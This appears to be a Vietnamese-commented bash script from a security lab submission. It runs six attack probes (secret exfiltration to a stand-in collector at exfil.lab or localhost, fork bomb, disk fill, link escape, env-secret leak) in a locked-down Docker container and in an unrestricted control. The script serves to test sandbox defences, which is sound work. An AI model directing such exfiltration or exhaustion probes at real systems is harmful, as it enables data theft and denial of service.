#!/usr/bin/env bash
# Bài 3.3 / 3.4 — chạy 6 probe trong container Docker có giới hạn, kèm đối chứng dương không giới hạn.
# Chạy từ thư mục gốc repo:  bash submission/2A202603644/run_container.sh "$LOGIX_API_KEY"
# (Git Bash trên Windows: đặt MSYS_NO_PATHCONV=1 để Docker nhận đúng đường dẫn.)
set -u
CANARY="${1:?truyền canary}"
REPO="$(pwd -W 2>/dev/null || pwd)"
OUT=submission/2A202603644/evidence
IMG=python:3.11-slim

# File mồi "ngoài workspace" nằm trong một volume riêng (ext4) để hard link có ý nghĩa ở lượt đối chứng.
docker volume rm -f d24decoy >/dev/null 2>&1
docker volume create d24decoy >/dev/null
docker run --rm -v d24decoy:/d $IMG sh -c 'mkdir -p /d/ws && : > /d/d24_outside.txt && chmod -R 777 /d'

# Listener đóng vai máy chủ kẻ tấn công, có network namespace riêng.
docker rm -f d24-listener >/dev/null 2>&1
docker run -d --name d24-listener -v "$REPO/lab:/lab:ro" $IMG python3 -u /lab/listener.py 8099 >/dev/null
sleep 2

# ---- Container CÓ giới hạn: mỗi cờ ứng với một đòn ----
LIMITED=(
  --network=none                          # exfiltration: không có NIC ngoài loopback riêng → không tới listener
  --pids-limit=128                        # fork_bomb: fork thứ ~128 nhận EAGAIN
  --tmpfs /tmp:rw,size=64m,mode=1777      # disk_fill: ghi quá 64 MB → ENOSPC
  --tmpfs /work/workspace/out:rw,size=16m,mode=1777   # vùng ghi duy nhất của agent, cũng có trần dung lượng
  --read-only                             # rootfs chỉ đọc: không cài cắm, không ghi ra ngoài vùng ghi
  -v "$REPO:/work:ro"                     # code + dữ liệu chỉ đọc
  -v d24decoy:/outside:ro                 # symlink/hard_link: file ngoài workspace chỉ đọc, KHÁC mount
  --cap-drop=ALL --security-opt=no-new-privileges --user 65534:65534   # không root, không leo quyền
  --memory=256m --cpus=1                  # trần RAM/CPU
  # KHÔNG có -e LOGIX_API_KEY             # env_secret: secret của host không được chuyển vào
)
COMMON_ENV=(-e PYTHONDONTWRITEBYTECODE=1 -e D24_EXFIL_URL=http://127.0.0.1:8099/collect)

echo "### Container CÓ giới hạn"
echo "docker run --rm ${LIMITED[*]} ${COMMON_ENV[*]} -e D24_OUTSIDE=/outside/d24_outside.txt -e D24_WORKSPACE=/work/workspace/out -w /work $IMG ..."
docker run --rm --name d24-limited "${LIMITED[@]}" "${COMMON_ENV[@]}" \
  -e D24_OUTSIDE=/outside/d24_outside.txt -e D24_WORKSPACE=/work/workspace/out -w /work \
  $IMG timeout 120 python3 probes/run_probes.py "$CANARY" > "$OUT/container-probes.json"
cat "$OUT/container-probes.json"
docker run --rm "${LIMITED[@]}" "${COMMON_ENV[@]}" -w /work \
  $IMG timeout 120 python3 lab/benign_check.py --no-sandbox > "$OUT/container-benign.json"
cat "$OUT/container-benign.json"
python probes/asr.py "$OUT/container-probes.json" "$OUT/container-benign.json"
echo "--- errno thật trong container có giới hạn"
docker run --rm "${LIMITED[@]}" "${COMMON_ENV[@]}" \
  -e D24_OUTSIDE=/outside/d24_outside.txt -e D24_WORKSPACE=/work/workspace/out -w /work \
  $IMG timeout 120 python3 submission/2A202603644/diag_errno.py "$CANARY"
echo "--- exfil tới exfil.lab (tên miền thật của lab) với --network=none"
docker run --rm "${LIMITED[@]}" -e PYTHONDONTWRITEBYTECODE=1 -e D24_EXFIL_URL=http://exfil.lab:8099/collect -w /work \
  $IMG python3 -c "import sys;sys.path.insert(0,'submission/2A202603644');import diag_errno as d;d.exfil(sys.argv[1])" "$CANARY"

# ---- Đối chứng dương: cùng image, cùng probe, BỎ giới hạn ----
echo; echo "### Đối chứng dương: container KHÔNG giới hạn (chung netns với listener, có env secret, mồi cùng mount)"
OPEN=(--network container:d24-listener -v "$REPO:/work:ro" -v d24decoy:/d
      -e LOGIX_API_KEY="$CANARY" -e D24_OUTSIDE=/d/d24_outside.txt -e D24_WORKSPACE=/d/ws -w /work)
docker run --rm "${OPEN[@]}" "${COMMON_ENV[@]}" $IMG timeout 120 python3 probes/run_probes.py "$CANARY" \
  > "$OUT/container-open-probes.json"
cat "$OUT/container-open-probes.json"
echo "--- errno/kết quả trong container không giới hạn"
docker run --rm "${OPEN[@]}" "${COMMON_ENV[@]}" $IMG timeout 120 python3 submission/2A202603644/diag_errno.py "$CANARY"
echo "--- file mồi sau đối chứng (>0 byte nghĩa là đã ghi xuyên link):"
docker run --rm -v d24decoy:/d $IMG sh -c 'wc -c /d/d24_outside.txt'

echo; echo "### Listener log"
docker logs d24-listener 2>&1
docker rm -f d24-listener >/dev/null
docker volume rm -f d24decoy >/dev/null
